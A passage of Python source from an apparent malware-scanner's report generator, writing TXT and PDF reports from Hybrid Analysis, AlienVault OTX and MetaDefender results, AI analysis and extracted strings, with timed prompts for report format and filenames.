                    f.write(f"File Hash: {ha_result.get('hash', 'N/A')}\n")
                    
                    # Links Section
                    if ha_result.get('detailed_report_link'):
                        f.write(f"Detailed Report Link: {ha_result['detailed_report_link']}\n")
                    if ha_result.get('search_link'):
                        f.write(f"Search Database Link: {ha_result['search_link']}\n")
                    
                    f.write("\n")
                    
                    # Threat Assessment
                    risk_level = ha_result.get('risk_level', 'UNKNOWN')
                    f.write(f"THREAT ASSESSMENT: [{risk_level}] {risk_level}\n")
                    f.write("\n")
                    
                    # Analysis Details
                    f.write("ANALYSIS BREAKDOWN:\n")
                    f.write(f"  Verdict: {ha_result.get('verdict', 'Unknown')}\n")
                    f.write(f"  Threat Score: {ha_result.get('threat_score', 'N/A')}\n")
                    f.write(f"  Analysis State: {ha_result.get('state', 'Unknown')}\n")
                    f.write(f"  Environment: {ha_result.get('environment_description', 'N/A')}\n")
                    f.write("\n")
                    
                    # Risk Interpretation
                    f.write("RISK INTERPRETATION:\n")
                    if ha_result.get('threat_detected'):
                        f.write("  [THREAT] Malicious activity detected in analysis report\n")
                    elif risk_level == 'HIGH':
                        f.write("  [CRITICAL] High threat score or malicious verdict\n")
                    elif risk_level == 'MEDIUM':
                        f.write("  [WARNING] Suspicious activity detected\n")
                    elif risk_level == 'CLEAN':
                        f.write("  [CLEAN] No significant threats detected\n")
                    else:
                        f.write("  [UNKNOWN] Unable to determine threat status\n")
                
                # Handle analysis pending cases
                elif ha_result.get('risk_level') == 'ANALYSIS_PENDING':
                    f.write(f"File Hash: {ha_result.get('hash', 'N/A')}\n")
                    f.write(f"Status: {ha_result.get('status', 'Unknown')}\n")
                    f.write("\n")
                    f.write(f"THREAT ASSESSMENT: [ORANGE] ANALYSIS PENDING\n")
                    f.write(f"Note: {ha_result.get('note', 'Analysis is pending or incomplete')}\n")
                    f.write("\n")
                    
                    if ha_result.get('search_link'):
                        f.write(f"Search Database Link: {ha_result['search_link']}\n")
                
                # Handle not analyzed cases
                elif ha_result.get('risk_level') == 'NOT_ANALYZED':
                    f.write(f"File Hash: {ha_result.get('hash', 'N/A')}\n")
                    f.write(f"Status: {ha_result.get('status', 'Unknown')}\n")
                    f.write("\n")
                    f.write(f"THREAT ASSESSMENT: [BLUE] NOT ANALYZED\n")
                    f.write(f"Note: {ha_result.get('note', 'File not found in database')}\n")
                    f.write("\n")
                    
                    if ha_result.get('search_link'):
                        f.write(f"Search Database Link: {ha_result['search_link']}\n")
                
                # Handle errors
                elif 'error' in ha_result:
                    f.write(f"File Hash: {ha_result.get('hash', 'N/A')}\n")
                    f.write(f"Error: {ha_result['error']}\n")
                    if ha_result.get('note'):
                        f.write(f"Note: {ha_result['note']}\n")
                    f.write("\n")
                    
                    if ha_result.get('search_link'):
                        f.write(f"Search Database Link: {ha_result['search_link']}\n")
                
                else:
                    # Fallback for other statuses
                    f.write(f"File Hash: {ha_result.get('hash', 'N/A')}\n")
                    f.write(f"Status: {ha_result.get('status', 'Unknown')}\n")
                    if ha_result.get('note'):
                        f.write(f"Note: {ha_result['note']}\n")
                    f.write("\n")
                    
                    if ha_result.get('search_link'):
                        f.write(f"Search Database Link: {ha_result['search_link']}\n")
                
                f.write("\n")
                f.write("Analyzed by: Hybrid Analysis API\n")
                
                if ha_result.get('sample_link'):
                    f.write(f"For detailed analysis, visit: {ha_result['sample_link']}\n")
                
                f.write("\n")
            else:
                f.write("Hybrid Analysis was not performed.\n")
            f.write("\n")

            # ALIENVAULT OTX RESULTS
            f.write("ALIENVAULT OTX THREAT INTEL:\n")
            f.write("="*50 + "\n")
            if otx_result and 'error' not in otx_result:
                f.write(f"Pulse Count: {otx_result.get('pulse_count', 0)}\n")
                f.write(f"Threat Status: {'THREAT DETECTED' if otx_result.get('threat_detected') else 'CLEAN'}\n")
                f.write(f"Report Link: {otx_result.get('link', 'N/A')}\n\n")
            else:
                f.write(f"Status: Not Scanned or Error\n\n")
            
            f.write("METADEFENDER CLOUD ANALYSIS:\n")
            f.write("-" * 30 + "\n")
            if metadefender_result and metadefender_result.get('status') == 'success':
                f.write(f"Status: Analysis Complete\n")
                f.write(f"Verdict: {metadefender_result.get('scan_all_result_a', 'Unknown')}\n")
                
                detected = metadefender_result.get('total_detected_avs', 0)
                total = metadefender_result.get('total_avs', 1)
                ratio = f"{detected}/{total} ({(detected/total*100):.1f}%)"
                f.write(f"Detection Ratio: {ratio}\n")
                f.write(f"Report Link: {metadefender_result.get('link', 'N/A')}\n\n")
            else:
                status = metadefender_result.get('error', 'Not Scanned') if metadefender_result else 'Not Scanned'
                f.write(f"Status: {status}\n\n")
            
            # Remediation Guidance Section
            if remediation_guidance and scan_results:
                f.write("COMPREHENSIVE MALWARE REMEDIATION GUIDANCE:\n")
                f.write("="*50 + "\n")
                f.write(f"{remediation_guidance}\n\n")
            
            # AI Analysis Section
            if ai_analysis:
                f.write("AI SECURITY ANALYSIS:\n")
                f.write("="*50 + "\n")
                f.write(f"{ai_analysis}\n\n")
            
            # Summary
            f.write("EXECUTIVE SUMMARY:\n")
            f.write("="*50 + "\n")
            f.write(f"Overall Risk Level: {'HIGH - THREATS DETECTED' if scan_results else 'LOW - CLEAN'}\n")
            f.write(f"Local Threats: {len(scan_results) if scan_results else 0}\n")
            f.write(f"VirusTotal Status: {vt_result.get('status', 'Not checked') if vt_result else 'Not checked'}\n")
            f.write(f"Hybrid Analysis Status: {ha_result.get('status', 'Not checked') if ha_result else 'Not checked'}\n")
            f.write(f"AI Analysis: {'Completed' if ai_analysis else 'Not available'}\n")
            f.write(f"Recommendation: {'IMMEDIATE ACTION REQUIRED - Quarantine file' if scan_results else 'File appears clean'}\n\n")
            
            # String Analysis Section
            if string_analysis:
                f.write("\n")
                f.write(string_analysis)
                f.write("\n")
            
            f.write("="*80 + "\n")
            f.write("End of Report\n")
            f.write("="*80 + "\n")
            
        return True
    except Exception as e:
        print(f"TXT generation error: {e}")
        return False

# In report_generator.py

# --- Main Handler Function ---
# In report_generator.py

# --- Main Handler Function ---
def generate_reports(input_path, results, **kwargs):
    """Handles user input and calls the correct report generation functions."""
    
    reports_dir = 'Reports'
    os.makedirs(reports_dir, exist_ok=True)
    
    # <-- FIX: Generate AI analysis FIRST, before preparing the report data.
    ai_analysis = None
    if results.get('local_threat_detected') and kwargs.get('ai_available'):
        print("Generating AI analysis for reports...")
        ai_analysis = generate_ai_analysis(
            results['local_threats'],
            input_path,
            kwargs.get('api_config')
        )
    # Add the result to the main results dictionary
    results['ai_analysis'] = ai_analysis
    
    # Generate string analysis
    string_analysis = None
    try:
        print("Performing string analysis...")
        extractor = StringExtractor()
        string_data = extractor.process_file(input_path)
        string_analysis = extractor.format_strings_for_report(string_data)
        results['string_analysis'] = string_analysis
    except Exception as e:
        print(f"String analysis failed: {e}")
        results['string_analysis'] = None

    # Now, the rest of the function can proceed as before
    print("\nSelect report format(s):")
    print("1. PDF only")
    print("2. TXT only")
    print("3. Both PDF and TXT (default)")
    print("[TIMER] You have 5 seconds to respond. Default option (3) will be selected automatically if no input is received.")
    format_choice = input_with_timeout("Enter choice (1-3, default: 3): ", timeout=5, default="3").strip() or "3"
    base_name = os.path.splitext(os.path.basename(input_path))[0]
    
    # Now this dictionary will correctly include the AI analysis and remediation guidance
    report_data = {
        "image_path": input_path,
        "scan_results": results.get('local_threats'),
        "ai_analysis": results.get('ai_analysis'),
        "vt_result": results.get('virustotal_result'),
        "ha_result": results.get('hybrid_result'),
        "exiftool_data": results.get('exiftool_data'),
        "string_analysis": results.get('string_analysis'),
        "remediation_guidance": results.get('remediation_guidance'),
    }
    
    # Generate PDF
    if format_choice in ["1", "3"]:
        try:
            pdf_filename = input_with_timeout(
                f"Enter PDF filename (default: {base_name}_report.pdf): ",
                timeout=5,
                default=f"{base_name}_report.pdf"
            ).strip() or f"{base_name}_report.pdf"
        except EOFError:
            # Handle case when input is not available (e.g., piped input)
            pdf_filename = f"{base_name}_report.pdf"
            print(f"Using default PDF filename: {pdf_filename}")
        if not pdf_filename.endswith('.pdf'): pdf_filename += '.pdf'

        # Create the full path including the 'Reports' folder
        full_pdf_path = os.path.join(reports_dir, pdf_filename)
        
        # Check if file already exists and warn user but continue anyway
        if os.path.exists(full_pdf_path):
            print(f"WARNING: File {full_pdf_path} already exists.")
            print("If it's open in a PDF viewer, please close it first.")
            print("Continuing with PDF generation and overwriting existing file...")
            # Try to remove the existing file to avoid permission issues
            try:
                os.remove(full_pdf_path)
            except Exception as e:
                print(f"Warning: Could not remove existing file: {e}")
                print("Will attempt to overwrite it directly.")

        
        print(f"\nGenerating PDF report: {full_pdf_path}")
        
        pdf_data = report_data.copy()
        pdf_data["output_pdf_path"] = full_pdf_path
        success = create_single_image_pdf_report(**pdf_data)
        
        if success:
            print("SUCCESS: PDF report saved.")
        else:
            print("ERROR: Failed to generate PDF. Try closing any PDF viewers and using a different filename.")

    # Generate TXT
    if format_choice in ["2", "3"]:
        try:
            txt_filename = input_with_timeout(
                f"Enter TXT filename (default: {base_name}_report.txt): ",
                timeout=5,
                default=f"{base_name}_report.txt"
            ).strip() or f"{base_name}_report.txt"
        except EOFError:
            # Handle case when input is not available (e.g., piped input)
            txt_filename = f"{base_name}_report.txt"
            print(f"Using default TXT filename: {txt_filename}")
        if not txt_filename.endswith('.txt'): txt_filename += '.txt'

        # <-- CHANGED: Create the full path including the 'Reports' folder
        full_txt_path = os.path.join(reports_dir, txt_filename)

        print(f"\nGenerating TXT report: {full_txt_path}")
        
        txt_data = report_data.copy()
        txt_data["output_txt_path"] = full_txt_path # <-- CHANGED: Use the full path
        success = create_txt_report(**txt_data)
        
        print("SUCCESS: TXT report saved." if success else "ERROR: Failed to generate TXT.")